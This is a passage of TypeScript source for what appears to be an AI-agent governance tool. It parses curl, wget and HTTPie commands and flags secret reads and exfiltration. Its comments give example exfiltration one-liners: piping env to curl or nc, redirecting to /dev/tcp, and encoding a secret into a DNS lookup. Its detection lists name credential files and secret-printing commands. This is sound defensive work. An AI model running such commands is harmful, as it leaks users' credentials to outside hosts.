/**
 * The HTTP sub-classifier.
 *
 * From `curl`, `wget`, `httpie` (`http`, `https`) and `xh` (`xh`, `xhs`) it
 * reads the request each segment makes: method (`-X`, and the POST that
 * `-d` implies), URL, host, path, body (inline, from a file, or from
 * standard input: a here-document, a here-string or an `echo` pipe), header
 * names (never values) and the files it uploads. `classifyHttpRequest`
 * (`../verbs`, shared with egress) then names the GraphQL operations
 * (aliases and batches resolved), the contract `op`, and the vendor rules'
 * risk ids (`paas.delete` for a Railway `volumeDelete`, …).
 *
 * It also raises `secrets.exfil` (critical) when a secret, or what a
 * secret-reading command prints, goes to the network:
 *   - piped: a secret read in an earlier stage of a pipeline whose sink reads
 *     standard input (`env | curl -d @- …`, `cat .env | nc host 80`,
 *     `printenv | ssh host`, `env > /dev/tcp/host/80`);
 *   - as a file: a sink uploads a secret file (`curl -d @.env`,
 *     `-T ~/.ssh/id_ed25519`, `scp ~/.aws/credentials host:`), or a file a
 *     secret read wrote earlier in the same command;
 *   - substituted: a secret read's output inside a sink's URL or body
 *     (`curl https://x/?k=$(env | base64)`), but not inside a header or
 *     `--user` value, where sending a token to its own API is the point;
 *   - by DNS: a lookup (`ping`, `dig`, `nslookup`, `host`, …) of a name with
 *     a high-entropy subdomain, a secret-named variable or a secret read's
 *     output in it (`ping -c 2 <secret>.example.net`).
 * and `secrets.read` for the reading segments themselves (`env`,
 * `printenv`, `cat .env`, `gh auth token`, `aws configure get …`).
 *
 * Nothing here returns a body, a header value or a query string.
 *
 * Pure: imports only this directory, `../verbs` and `../contract` types, so
 * `@swayantra/policy/commands` stays free of Cedar.
 */
import type { ClassifierHttp } from '../contract';
import { classifyHttpRequest, moreSevere, parseRequestUrl, type HttpRequestClassification } from '../verbs';
import type { RiskId } from './catalog';
import type { FlagSpec } from './flags';
import { isGithubGraphql } from './http-rules';
import { splitFlags, type NormalisedCommand, type NormalisedSegment } from './normalise';
import { isSafeEnvRead, safeEnvSetFor, SECRET_ENV_NAME } from './safe-env';
import { inheritsStdin, outputTargets, pipePredecessors, stdinSources, substitutionsOf } from './segments';

export type HttpTool = 'curl' | 'wget' | 'httpie' | 'xh' | 'swayantra';
export type HttpBodySource = 'none' | 'inline' | 'file' | 'stdin';

export interface HttpCommandRequest {
  /** Index in `NormalisedCommand.segments`. */
  segment: number;
  tool: HttpTool;
  method: string;
  host: string;
  path: string;
  bodySource: HttpBodySource;
  /** The body text was read in full (inline, or a known here-document or pipe), so the GraphQL operations are complete. */
  bodyKnown: boolean;
  /** Reads standard input for its body or upload (`-d @-`, `-T -`, httpie with nothing else to send). */
  readsStdin: boolean;
  /** Files it sends, as written (`@.env` gives `.env`). */
  files: string[];
  /** Header names, lower case, unique. */
  headerNames: string[];
  /** TLS verification is off (`-k`, `--insecure`, `--no-check-certificate`, `--verify=no`). */
  insecure: boolean;
  /** The URL carries a query string (curl `-G -d …` and HTTPie `==` items included). Content-free: the query itself is never kept. */
  hasQuery: boolean;
  /** A path segment looks like encoded data (`pathLooksEncoded`): data can ride in a GET's path. */
  pathHighEntropy: boolean;
  classification: HttpRequestClassification;
}

export type ExfilKind = 'pipe' | 'file' | 'substitution' | 'dns' | 'redirect';

export interface ExfilFinding {
  kind: ExfilKind;
  /** The segment that sends. */
  segment: number;
  /** The secret-reading segment, when there is one (-1 for a secret file or a high-entropy name). */
  from: number;
}

export interface HttpCommandClassification {
  requests: HttpCommandRequest[];
  /** Segments that read a secret (`secrets.read`). */
  secretReads: number[];
  exfil: ExfilFinding[];
  /** `secrets.read`, `secrets.exfil` and the requests' vendor ids, unique and sorted. */
  riskIds: RiskId[];
  /** The contract's `command.http`: method, host and path of the most consequential request (the first among equals); GraphQL operations across all of them. */
  http: ClassifierHttp;
}

const HTTP_PROGRAMS: Readonly<Record<string, HttpTool>> = { curl: 'curl', wget: 'wget', http: 'httpie', https: 'httpie', xh: 'xh', xhs: 'xh' };

export interface HttpHelperArgs {
  method: string;
  url: string;
  headers: Record<string, string>;
  data: string | null;
}

/** The helper and the server use the same grammar to bind the signed request to its hook argv. */
export function parseHttpHelperArgs(argv: readonly string[]): HttpHelperArgs {
  const [method, url, ...flags] = argv;
  if (!method || !/^(GET|HEAD|POST|PUT|PATCH|DELETE|OPTIONS)$/i.test(method) || !url) throw new Error('expected METHOD URL');
  const parsed = /^https?:\/\//i.test(url) ? parseRequestUrl(url) : null;
  if (!parsed || !/^https?:$/.test(parsed.protocol) || parsed.username || parsed.password) throw new Error('expected an absolute HTTP(S) URL without credentials');
  const headers: Record<string, string> = {};
  let data: string | null = null;
  for (let i = 0; i < flags.length; i += 2) {
    const flag = flags[i], value = flags[i + 1];
    if (value === undefined) throw new Error(`${flag} needs a value`);
    if (flag === '-H') {
      const colon = value.indexOf(':');
      const name = value.slice(0, colon).trim().toLowerCase();
      if (colon < 1 || !/^[!#$%&'*+.^_`|~0-9a-z-]+$/.test(name) || /[\r\n\0]/.test(value)) throw new Error('invalid header');
      if (name in headers) throw new Error('duplicate header');
      headers[name] = value.slice(colon + 1).trim();
    } else if (flag === '--data') {
      if (data !== null || !(value === '-' || (value.startsWith('@') && value.length > 1))) throw new Error('--data expects one @file or -');
      data = value;
    } else throw new Error(`unknown option ${flag}`);
  }
  if (data !== null && /^(GET|HEAD)$/i.test(method)) throw new Error('GET and HEAD cannot carry --data');
  return { method: method.toUpperCase(), url, headers, data };
}

/** The CLI's names: `swayantra` and, from Stage B part 2 of the rename, `governagents` (the old name stays an alias). */
const SELF_CLI: ReadonlySet<string> = new Set(['swayantra', 'governagents']);

/**
 * Only the executable spelling is canonicalised; all command arguments stay byte-for-byte bound. Both CLI names
 * give the one spelling `swayantra http …`, so a lease opened under one name is met by a helper started under the other.
 */
export function canonicalHttpHelperArgv(argv: readonly string[]): string[] {
  return SELF_CLI.has(argv[0]?.split('/').at(-1) ?? '') && argv[1] === 'http' ? ['swayantra', ...argv.slice(1)] : [...argv];
}

/**
 * The spelling both sides of a lease hash: the hook when it opens the lease (`leaseArgvOf`) and the daemon when a
 * helper fetches (packages/cli/src/daemon/service.ts). The HTTP helper's canonical spelling, and `git` by its name
 * alone: the git credential helper can only report the program as `git` (`parentGitArgv`; macOS's /usr/bin/git runs
 * Xcode's git with a full-path argv[0]), so a lease for `/usr/bin/git push` must bind `git push` too (review).
 * Every other word is bound byte for byte.
 */
export function canonicalLeaseArgv(argv: readonly string[]): string[] {
  const name = argv[0]?.split(/[\\/]/).at(-1) ?? '';
  if (name === 'git' || /^git\.exe$/i.test(name)) return ['git', ...argv.slice(1)];
  return canonicalHttpHelperArgv(argv);
}

/**
 * The argv a lease binds (its hash): what the helper that fetches the credential presents, in `canonicalLeaseArgv`'s
 * spelling. For `swayantra exec --source <s> -- <program> …`, the program's own argv, which is what the exec wrapper
 * asks the daemon with (packages/cli/src/exec/source.ts). Hashing the wrapper's argv
 * made every exec lease an `argv-mismatch`. The wrapper takes `--source <s>` and `--source=<s>` alike (P1 review of
 * f658e4d8: the second spelling bound the wrapper's argv, so its lease could never match).
 */
export function leaseArgvOf(argv: readonly string[]): string[] {
  if (SELF_CLI.has(argv[0]?.split('/').at(-1) ?? '') && argv[1] === 'exec') {
    const end = argv.indexOf('--');
    const sourced = argv.slice(2, end).some((a) => a === '--source' || a.startsWith('--source='));
    if (end > 2 && sourced && end + 1 < argv.length) return canonicalLeaseArgv(argv.slice(end + 1));
  }
  return canonicalLeaseArgv(argv);
}

/** Classify every HTTP request, secret read and exfiltration in a normalised command. Never throws. */
/** `safeEnvNames`: the names `printenv` may read without a hold (./safe-env.ts); absent, the default list. */
export function classifyHttpCommand(n: NormalisedCommand, opts: { safeEnvNames?: readonly string[] } = {}): HttpCommandClassification {
  const requests: HttpCommandRequest[] = [];
  n.segments.forEach((seg, i) => {
    const argv = seg.words.map((w) => w.value);
    const tool = SELF_CLI.has(seg.program) && argv[1] === 'http' ? 'swayantra' : HTTP_PROGRAMS[seg.program];
    if (!tool) return;
    try {
      if (tool === 'swayantra') {
        const parsed = parseHttpHelperArgs(argv.slice(2));
        const parts: BodyParts = { inline: [], files: [], stdin: parsed.data === '-' };
        if (parsed.data?.startsWith('@')) parts.files.push(parsed.data.slice(1));
        requests.push(build(n, i, tool, parsed.url, parsed.method, parts, Object.keys(parsed.headers), false));
      } else requests.push(...requestsOf(n, i, seg, tool));
    } catch {
      /* an unreadable request adds nothing; the normaliser reports opaque input */
    }
  });
  const safe = safeEnvSetFor(opts.safeEnvNames);
  const secretReads = n.segments.map((s, i) => (isSecretRead(s, safe) ? i : -1)).filter((i) => i >= 0);
  const exfil = findExfil(n, requests, new Set(secretReads));
  const ids = new Set<RiskId>();
  for (const r of requests) for (const id of r.classification.riskIds) ids.add(id);
  if (secretReads.length) ids.add('secrets.read');
  if (exfil.length) ids.add('secrets.exfil');
  return { requests, secretReads, exfil, riskIds: [...ids].sort(), http: contractHttp(requests) };
}

function contractHttp(requests: readonly HttpCommandRequest[]): ClassifierHttp {
  if (!requests.length) return { method: '', host: '', path: '', graphqlOperations: [] };
  let top = requests[0]!;
  for (const r of requests.slice(1)) if (moreSevere(top.classification, r.classification) !== top.classification) top = r;
  return { method: top.method, host: top.host, path: top.path, graphqlOperations: [...new Set(requests.flatMap((r) => r.classification.graphqlOperations))] };
}

// ---------------------------------------------------------------------------
// curl
// ---------------------------------------------------------------------------

const CURL_DATA = new Set(['--data', '--data-raw', '--data-binary', '--data-urlencode', '--data-ascii', '--json']);

function requestsOf(n: NormalisedCommand, i: number, seg: NormalisedSegment, tool: HttpTool): HttpCommandRequest[] {
  if (tool === 'curl') return curlRequests(n, i, seg);
  if (tool === 'wget') return wgetRequests(n, i, seg);
  return httpieRequests(n, i, seg, tool);
}

interface BodyParts {
  inline: string[];
  files: string[];
  stdin: boolean;
}

function stdinText(n: NormalisedCommand, i: number): { text: string; known: boolean } {
  const src = stdinSources(n, i);
  if (!src.length) return { text: '', known: !inheritsStdin(n.segments[i]!) };
  return { text: src.filter((s) => s.known).map((s) => s.text).join('\n'), known: src.every((s) => s.known) };
}

function build(n: NormalisedCommand, i: number, tool: HttpTool, url: string, method: string, parts: BodyParts, headerNames: string[], insecure: boolean, extraQuery = ''): HttpCommandRequest {
  let body = parts.inline.join('&');
  let known = !parts.files.length;
  if (parts.stdin) {
    const s = stdinText(n, i);
    body = body ? `${body}&${s.text}` : s.text;
    known = known && s.known;
  }
  const bodySource: HttpBodySource = parts.stdin ? 'stdin' : parts.files.length ? 'file' : parts.inline.length ? 'inline' : 'none';
  const withQuery = extraQuery ? `${url}${url.includes('?') ? '&' : '?'}${extraQuery}` : url;
  let classification = classifyHttpRequest({ method, url: withQuery, body });
  // P1 review of 6655a638: a GraphQL body sent to GitHub from a file (or input the command does not show) may be a
  // merge mutation the classifier cannot read; it is `shell.opaque`, the approve tier, as an unread GraphQL body is.
  if (!known && classification.method === 'POST' && isGithubGraphql(classification.host, classification.path) && !classification.riskIds.includes('shell.opaque')) {
    classification = { ...classification, riskIds: [...classification.riskIds, 'shell.opaque' as RiskId].sort() };
  }
  const parsed = parseRequestUrl(withQuery);
  return {
    segment: i,
    tool,
    method: classification.method,
    host: classification.host,
    path: classification.path,
    bodySource,
    bodyKnown: known,
    readsStdin: parts.stdin,
    files: parts.files,
    headerNames: [...new Set(headerNames)],
    insecure,
    hasQuery: parsed ? parsed.search.length > 1 : withQuery.includes('?'),
    pathHighEntropy: pathLooksEncoded(parsed ? parsed.pathname : ''),
    classification,
  };
}

function curlRequests(n: NormalisedCommand, i: number, seg: NormalisedSegment): HttpCommandRequest[] {
  const ov = seg.optionValues;
  const urls = [...ov.filter((o) => o.flag === '--url').map((o) => o.value), ...seg.operands];
  if (!urls.length) return [];
  const parts: BodyParts = { inline: [], files: [], stdin: false };
  let hasData = false;
  let form = false;
  let upload = false;
  for (const o of ov) {
    if (CURL_DATA.has(o.flag)) {
      hasData = true;
      dataPart(o.flag, o.value, parts);
    } else if (o.flag === '--form' || o.flag === '--form-string') {
      form = true;
      if (o.flag === '--form') {
        const m = /^[^=]*=([@<])(.*)$/.exec(o.value);
        if (m) fileOrStdin(m[2]!.replace(/;.*$/, ''), parts);
        else parts.inline.push(o.value);
      } else parts.inline.push(o.value);
    } else if (o.flag === '--upload-file') {
      upload = true;
      fileOrStdin(o.value, parts);
    } else if (o.flag === '--config') {
      // A config file (`-K -` reads it from standard input) can hold any request: its body is unknown.
      if (o.value === '-') parts.stdin = true;
      else parts.files.push(o.value);
    }
  }
  const explicit = [...ov].reverse().find((o) => o.flag === '--request')?.value;
  const get = seg.flags.includes('--get');
  let method = explicit ? explicit.toUpperCase() : seg.flags.includes('--head') ? 'HEAD' : upload ? 'PUT' : (hasData && !get) || form ? 'POST' : 'GET';
  let extraQuery = '';
  if (get && hasData) {
    extraQuery = parts.inline.join('&');
    parts.inline = [];
    if (!explicit) method = 'GET';
  }
  const headers = ov.filter((o) => o.flag === '--header').map((o) => headerName(o.value)).filter(Boolean);
  const insecure = seg.flags.includes('--insecure');
  return urls.map((u) => build(n, i, 'curl', u, method, parts, headers, insecure, extraQuery));
}

function dataPart(flag: string, value: string, parts: BodyParts): void {
  if (flag === '--data-raw') {
    parts.inline.push(value);
    return;
  }
  if (flag === '--data-urlencode') {
    // `content`, `=content`, `name=content`, `@file`, `name@file`.
    const at = /^([^=@]*)@(.*)$/.exec(value);
    if (at && !value.includes('=')) {
      fileOrStdin(at[2]!, parts);
      return;
    }
    parts.inline.push(value.startsWith('=') ? value.slice(1) : value);
    return;
  }
  if (value.startsWith('@')) {
    fileOrStdin(value.slice(1), parts);
    return;
  }
  parts.inline.push(value);
}

function fileOrStdin(path: string, parts: BodyParts): void {
  if (path === '-' || path === '/dev/stdin') parts.stdin = true;
  else if (path === '.') parts.stdin = true; // `curl -T .`: standard input, non-blocking
  else parts.files.push(path);
}

function headerName(h: string): string {
  if (h.startsWith('@')) return '';
  const m = /^\s*([^:;\s]+)\s*[:;]/.exec(h);
  return m ? m[1]!.toLowerCase() : '';
}

// ---------------------------------------------------------------------------
// wget
// ---------------------------------------------------------------------------

const WGET_SPEC: FlagSpec = {
  value: 'OoaiBetTwQPUlARDIX',
  longValue: [
    '--method', '--post-data', '--post-file', '--body-data', '--body-file', '--header', '--output-document', '--output-file', '--append-output', '--input-file', '--base',
    '--execute', '--tries', '--timeout', '--wait', '--quota', '--directory-prefix', '--user-agent', '--level', '--accept', '--reject', '--domains', '--user', '--password',
    '--http-user', '--http-password', '--referer', '--load-cookies', '--save-cookies', '--ca-certificate', '--certificate', '--private-key', '--config',
  ],
  canonical: { '-O': '--output-document', '-o': '--output-file', '-i': '--input-file', '-U': '--user-agent', '-e': '--execute', '-q': '--quiet', '-S': '--server-response', '-c': '--continue', '-N': '--timestamping', '-r': '--recursive', '-m': '--mirror', '-b': '--background', '-v': '--verbose' },
};

function wgetRequests(n: NormalisedCommand, i: number, seg: NormalisedSegment): HttpCommandRequest[] {
  const a = splitFlags(seg.args, WGET_SPEC);
  if (!a.operands.length) return [];
  const parts: BodyParts = { inline: [], files: [], stdin: false };
  const val = (f: string) => a.optionValues.filter((o) => o.flag === f).map((o) => o.value);
  for (const d of [...val('--post-data'), ...val('--body-data')]) parts.inline.push(d);
  for (const f of [...val('--post-file'), ...val('--body-file')]) fileOrStdin(f, parts);
  const m = val('--method').pop();
  const method = m ? m.toUpperCase() : val('--post-data').length || val('--post-file').length ? 'POST' : a.flags.includes('--spider') ? 'HEAD' : 'GET';
  const headers = val('--header').map(headerName).filter(Boolean);
  const insecure = a.flags.includes('--no-check-certificate');
  return a.operands.map((u) => build(n, i, 'wget', u, method, parts, headers, insecure));
}

// ---------------------------------------------------------------------------
// HTTPie and xh
// ---------------------------------------------------------------------------

const HTTPIE_SPEC: FlagSpec = {
  value: 'aAopsP',
  longValue: [
    '--auth', '--auth-type', '--output', '--session', '--session-read-only', '--verify', '--cert', '--cert-key', '--cert-key-pass', '--proxy', '--timeout', '--max-redirects',
    '--max-headers', '--print', '--pretty', '--style', '--format-options', '--default-scheme', '--boundary', '--raw', '--ssl', '--ciphers', '--response-charset',
    '--response-mime', '--bearer', '--http-version', '--resolve', '--interface', '--unix-socket', '--history-print',
  ],
  canonical: { '-a': '--auth', '-A': '--auth-type', '-o': '--output', '-p': '--print', '-s': '--style', '-P': '--history-print', '-f': '--form', '-j': '--json', '-v': '--verbose', '-h': '--headers', '-b': '--body', '-I': '--ignore-stdin', '-F': '--follow', '-d': '--download', '-c': '--continue', '-x': '--compress', '-q': '--quiet', '-k': '--insecure' },
  posix: false,
};

const HTTP_METHODS = new Set(['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE', 'CONNECT']);
/** HTTPie request-item separators, longest first at each position. */
const ITEM_SEPARATORS = [':=@', '=@', '==', ':=', '=', '@', ':', ';'] as const;
type ItemSep = (typeof ITEM_SEPARATORS)[number];

function splitItem(item: string): { key: string; sep: ItemSep; value: string } | undefined {
  for (let k = 0; k < item.length; k++) {
    if (item[k] === '\\') { k++; continue; }
    for (const sep of ITEM_SEPARATORS) if (item.startsWith(sep, k)) return { key: item.slice(0, k).replace(/\\(.)/g, '$1'), sep, value: item.slice(k + sep.length) };
  }
  return undefined;
}

function httpieRequests(n: NormalisedCommand, i: number, seg: NormalisedSegment, tool: HttpTool): HttpCommandRequest[] {
  const a = splitFlags(seg.args, HTTPIE_SPEC);
  const ops = [...a.operands];
  if (!ops.length) return [];
  let method = '';
  if (ops.length >= 2 && /^[A-Za-z]+$/.test(ops[0]!) && HTTP_METHODS.has(ops[0]!.toUpperCase())) method = ops.shift()!.toUpperCase();
  const rawUrl = ops.shift()!;
  const httpsDefault = seg.program === 'https' || seg.program === 'xhs' || a.flags.includes('--https') || a.optionValues.some((o) => o.flag === '--default-scheme' && o.value === 'https');
  const scheme = httpsDefault ? 'https' : 'http';
  // `:3000/x` is localhost:3000/x and `:/x` is localhost/x (HTTPie's and xh's shorthand).
  const rest = rawUrl.slice(1);
  const url = rawUrl.startsWith(':') ? `${scheme}://localhost${rest === '' || rest.startsWith('/') ? rest : `:${rest}`}` : /^[a-z][a-z0-9+.-]*:\/\//i.test(rawUrl) ? rawUrl : `${scheme}://${rawUrl}`;
  const parts: BodyParts = { inline: [], files: [], stdin: false };
  const json: Record<string, unknown> = {};
  const form: string[] = [];
  const query: string[] = [];
  const headers: string[] = [];
  let data = false;
  for (const item of ops) {
    const it = splitItem(item);
    if (!it) continue;
    switch (it.sep) {
      case ':':
      case ';':
        headers.push(it.key.toLowerCase());
        break;
      case '==':
        query.push(`${encodeURIComponent(it.key)}=${encodeURIComponent(it.value)}`);
        break;
      case '=':
        data = true;
        json[it.key] = it.value;
        form.push(`${encodeURIComponent(it.key)}=${encodeURIComponent(it.value)}`);
        break;
      case ':=':
        data = true;
        try {
          json[it.key] = JSON.parse(it.value);
        } catch {
          json[it.key] = it.value;
        }
        break;
      case '=@':
      case ':=@':
      case '@':
        data = true;
        fileOrStdin(it.value.replace(/;type=.*$/, ''), parts);
        break;
    }
  }
  const raw = a.optionValues.find((o) => o.flag === '--raw')?.value;
  if (raw !== undefined) {
    data = true;
    parts.inline.push(raw);
  } else if (Object.keys(json).length) parts.inline.push(a.flags.includes('--form') ? form.join('&') : JSON.stringify(json));
  // With nothing to send, HTTPie and xh send standard input when it is redirected or piped (not with `--ignore-stdin`).
  if (!data && !a.flags.includes('--ignore-stdin') && (stdinSources(n, i).length || inheritsStdin(seg))) {
    parts.stdin = true;
    data = true;
  }
  const insecure = a.flags.includes('--insecure') || a.optionValues.some((o) => o.flag === '--verify' && /^(?:no|false)$/i.test(o.value));
  return [build(n, i, tool, url, method || (data ? 'POST' : 'GET'), parts, headers, insecure, query.join('&'))];
}

// ---------------------------------------------------------------------------
// Secret reads
// ---------------------------------------------------------------------------

const READERS = new Set([
  'cat', 'bat', 'batcat', 'less', 'more', 'head', 'tail', 'tac', 'nl', 'strings', 'xxd', 'hexdump', 'od', 'base64', 'base32', 'grep', 'egrep', 'fgrep', 'rg', 'ag',
  'awk', 'gawk', 'sed', 'cut', 'sort', 'uniq', 'jq', 'yq', 'tr', 'gzip', 'bzip2', 'xz', 'zstd', 'tar', 'zip', 'openssl', 'gpg', 'dd', 'paste', 'column', 'pr', 'fold', 'rev',
]);

/** A path whose contents are a secret: env files, private keys, cloud and tool credentials, Govern Agents' own keys. Shared by the exfil rule; the sensitivity sets classify the same files for file tools. */
export function isSecretPath(p: string): boolean {
  if (!p || p.startsWith('-')) return false;
  const v = p.replace(/\\/g, '/').replace(/^(?:if=|file=|@)/, '');
  const base = v.replace(/\/+$/, '').replace(/^.*\//, '');
  if (/^\.env(?:$|\.(?!example$|sample$|template$|dist$|defaults$)[^/]*$|\*$)/i.test(base)) return true;
  if (/^(?:\.envrc|\.dev\.vars|\.netrc|_netrc|\.npmrc|\.pypirc|\.git-credentials|\.pgpass|\.my\.cnf|\.vault-token|\.secrets?|credentials(?:\.json|\.toml|\.db)?|application_default_credentials\.json|access_tokens\.db|accessTokens\.json|msal_token_cache\.(?:json|bin)|credentials\.tfrc\.json|kubeconfig)$/i.test(base)) return true;
  if (/^secrets?\.(?:json|ya?ml|toml|env)$/i.test(base)) return true;
  if (/\.(?:pem|key|p12|pfx|keystore|jks|ppk)$/i.test(base) && !/\.pub(?:\.pem)?$/i.test(base)) return true;
  if (/^id_(?:rsa|dsa|ecdsa|ed25519)(?:_sk)?(?:$|\*$)|^id_\*$/i.test(base)) return true;
  if (/(?:^|\/)\.ssh\/(?:id_[^/]*|[^/]*\.pem)$/.test(v) && !/\.pub$/.test(v)) return true;
  if (/(?:^|\/)\.aws\/credentials$|(?:^|\/)\.kube\/config$|(?:^|\/)\.docker\/config\.json$|(?:^|\/)\.config\/gh\/hosts\.ya?ml$|(?:^|\/)\.azure\//.test(v)) return true;
  if (/(?:^|\/)\.config\/gcloud\/.*(?:credential|token)/i.test(v)) return true;
  if (/(?:^|\/)\.(?:swayantra|governagents)\/keys(?:\/|$)/.test(v)) return true;
  if (/^\/proc\/[^/]+\/environ$/.test(v)) return true;
  if (/(?:^|\/)secrets\/kubernetes\.io\/serviceaccount(?:\/|$)|^(?:\/private)?\/etc\/(?:shadow|gshadow|master\.passwd)-?$/.test(v)) return true;
  // Coding agents' stored sign-ins (Codex, Claude Code, Copilot, the Gemini CLI).
  if (/(?:^|\/)\.codex\/auth\.json$|(?:^|\/)\.claude\/\.credentials\.json$|(?:^|\/)\.claude\.json$|(?:^|\/)\.config\/github-copilot\/(?:hosts|apps)\.json$|(?:^|\/)\.gemini\/oauth_creds\.json$/.test(v)) return true;
  // A credential store sent whole (`scp -r ~/.ssh host:`, `tar czf - ~/.aws | nc …`): the `.ssh` directory anywhere, the others under home.
  const dir = v.replace(/\/+$/, '');
  if (/(?:^|\/)\.ssh$/.test(dir)) return true;
  if (/^(?:~|\$HOME|\$\{HOME\}|\/Users\/[^/]+|\/home\/[^/]+|\/root)\/(?:\.aws|\.kube|\.docker|\.azure|\.config\/gcloud|\.config\/gh|\.config\/github-copilot|\.gemini|\.codex|\.claude|\.swayantra|\.governagents)$/.test(dir)) return true;
  return false;
}

/** A variable whose name says it holds a secret (`$GITHUB_TOKEN`, `${AWS_SECRET_ACCESS_KEY}`, `$DATABASE_URL`). */
export function hasSecretVariable(word: string): boolean {
  const re = /\$\{?([A-Za-z_][A-Za-z0-9_]*)/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(word))) if (SECRET_ENV_NAME.test(m[1]!)) return true;
  return false;
}

/** `[program, subcommand words…]` prefixes that print a secret. */
const SECRET_COMMANDS: ReadonlyArray<readonly string[]> = [
  ['gh', 'auth', 'token'],
  ['aws', 'configure', 'export-credentials'],
  ['aws', 'sts', 'get-session-token'],
  ['aws', 'sts', 'assume-role'],
  ['aws', 'secretsmanager', 'get-secret-value'],
  ['aws', 'ecr', 'get-login-password'],
  ['aws', 'codeartifact', 'get-authorization-token'],
  ['gcloud', 'auth', 'print-access-token'],
  ['gcloud', 'auth', 'print-identity-token'],
  ['gcloud', 'auth', 'application-default', 'print-access-token'],
  ['gcloud', 'secrets', 'versions', 'access'],
  ['az', 'account', 'get-access-token'],
  ['az', 'keyvault', 'secret', 'show'],
  ['op', 'read'],
  ['op', 'item', 'get'],
  ['vault', 'kv', 'get'],
  ['vault', 'read'],
  ['vault', 'print', 'token'],
  ['security', 'find-generic-password'],
  ['security', 'find-internet-password'],
  ['kubectl', 'config', 'view'],
  ['doppler', 'secrets'],
  ['heroku', 'config'],
  ['heroku', 'config:get'],
  ['railway', 'variables'],
  ['git', 'credential', 'fill'],
  ['pass', 'show'],
  ['gopass', 'show'],
];

/** The segment prints a secret or the environment. `safe`: names `printenv` may read without a hold (./safe-env.ts). */
export function isSecretRead(seg: NormalisedSegment, safe?: ReadonlySet<string>): boolean {
  const p = seg.program;
  // `safe` is a Set only when a caller passes one (`segments.some(isSecretRead)` passes an index).
  if (p === 'printenv') return !isSafeEnvRead(seg, safe instanceof Set ? safe : undefined);
  if (p === 'env' && seg.operands.length === 0) return true;
  if ((p === 'set' && seg.args.length === 0) || (p === 'export' && (seg.args.length === 0 || seg.args.includes('-p')))) return true;
  if ((p === 'declare' || p === 'typeset') && seg.args.some((x) => /^-[a-zA-Z]*[px]/.test(x)) && !seg.args.some((x) => !x.startsWith('-'))) return true;
  if ((p === 'echo' || p === 'printf') && seg.words.slice(1).some((w) => hasSecretVariable(w.raw))) return true;
  for (const r of seg.origin.redirects) if ((r.op === '<' || r.op === '<>') && r.target && isSecretPath(r.target.value)) return true;
  if (READERS.has(p) && [...seg.operands, ...seg.optionValues.map((o) => o.value)].some(isSecretPath)) return true;
  // Programs with a subcommand table (`kubectl`, `git`) keep the subcommand out of `operands`.
  const ops = [...(seg.subcommand ? seg.subcommand.split(' ') : []), ...seg.operands];
  const words = [p, ...ops];
  if (SECRET_COMMANDS.some((c) => c.every((w, k) => words[k] === w))) {
    // `kubectl config view` prints credentials only with `--raw`; `heroku config` prints them always.
    if (p === 'kubectl' && !seg.args.includes('--raw')) return false;
    return true;
  }
  if (p === 'aws' && ops[0] === 'configure' && ops[1] === 'get' && /secret|key|token|session/i.test(ops[2] ?? '')) return true;
  if (p === 'aws' && ops[0] === 'ssm' && /^get-parameters?(?:-by-path)?$/.test(ops[1] ?? '') && seg.args.includes('--with-decryption')) return true;
  if (p === 'gh' && ops[0] === 'auth' && ops[1] === 'status' && (seg.args.includes('--show-token') || seg.args.includes('-t'))) return true;
  // A Secret read that shows its object: `get` with an output format (or a template), and `edit`, which opens the whole
  // object. Plain `get secrets` prints the server's table (names, type, age: no data) and stays clear.
  if (KUBECTL_PROGRAMS.has(p) && (ops[0] === 'get' || ops[0] === 'edit') && kubectlNamesSecrets(seg.args)
    && (ops[0] === 'edit' || seg.args.some((x) => /^(?:-o|--output|--template)(?:=|$)|^-o\w/.test(x)))) return true;
  if (/^docker-credential-/.test(p) && ops[0] === 'get') return true;
  return false;
}

/** kubectl and the programs that take its arguments. */
const KUBECTL_PROGRAMS: ReadonlySet<string> = new Set(['kubectl', 'oc', 'kubecolor']);
/** kubectl options that take a value, so the kind is found wherever the options sit. */
const KUBECTL_VALUE_OPTIONS: ReadonlySet<string> = new Set(['-o', '--output', '-n', '--namespace', '--context', '--cluster', '--user', '--kubeconfig', '-l', '--selector', '--field-selector', '--template', '-f', '--filename', '-k', '--kustomize', '-L', '--label-columns', '--sort-by', '--request-timeout', '-s', '--server', '--token', '--as', '--as-group', '--as-uid', '-c', '--container', '--chunk-size', '--subresource', '--profile', '-v', '--v']);
/**
 * Whether a kubectl `get`/`edit` names Secrets as its kind: `secret`, `secrets`, `secrets.v1`, a comma list holding one
 * (`configmap,secret`), or a `secret/<name>` operand. The kind is the first word after the
 * verb wherever the options sit (`get -o yaml secret db`), not only straight after it.
 */
function kubectlNamesSecrets(args: readonly string[]): boolean {
  const positional: string[] = [];
  for (let i = 0; i < args.length; i += 1) {
    const a = args[i]!;
    if (a === '--') break;
    if (a.startsWith('-')) { if (!a.includes('=') && KUBECTL_VALUE_OPTIONS.has(a)) i += 1; continue; }
    positional.push(a);
  }
  const verbAt = positional.findIndex((w) => w === 'get' || w === 'edit');
  if (verbAt < 0) return false;
  const rest = positional.slice(verbAt + 1);
  const kind = rest[0] ?? '';
  const kinds = [...(kind.includes('/') ? [] : kind.split(',')), ...rest.filter((w) => w.includes('/')).map((w) => w.slice(0, w.indexOf('/')))];
  return kinds.some((k) => /^secrets?(?:\.[a-z0-9.-]*)?$/i.test(k));
}

// ---------------------------------------------------------------------------
// Exfiltration
// ---------------------------------------------------------------------------

/** Programs that send their standard input to the network. */
const STDIN_SINKS = new Set(['nc', 'ncat', 'netcat', 'socat', 'telnet', 'ssh', 'sftp']);
const TRANSFER = new Set(['scp', 'rsync', 'sftp']);
/** `host:path` or `user@host:path` (not `./a:b` or an absolute path). */
const REMOTE_PATH = /^(?:[^/@\s]+@)?[^/:\s]+:/;
const DNS_PROGRAMS = new Set(['ping', 'ping6', 'fping', 'dig', 'nslookup', 'host', 'drill', 'kdig', 'delv', 'getent', 'resolvectl', 'traceroute', 'traceroute6', 'tracepath', 'mtr']);
/** The programs that look a name up (`risk.exfil`'s DNS rule reads the same list). */
export const DNS_LOOKUP_PROGRAMS: ReadonlySet<string> = DNS_PROGRAMS;
/** Option words whose value is a credential the request is meant to carry. */
const CREDENTIAL_OPTIONS = /^(?:-H|--header|-u|--user|-U|--proxy-user|--oauth2-bearer|--http-user|--http-password|--password|--auth|-a|--bearer)$/;
const CREDENTIAL_ATTACHED = /^(?:-H|--header=|-u|--user=|--oauth2-bearer=|--http-password=|--password=|--auth=|-a|--bearer=)/;

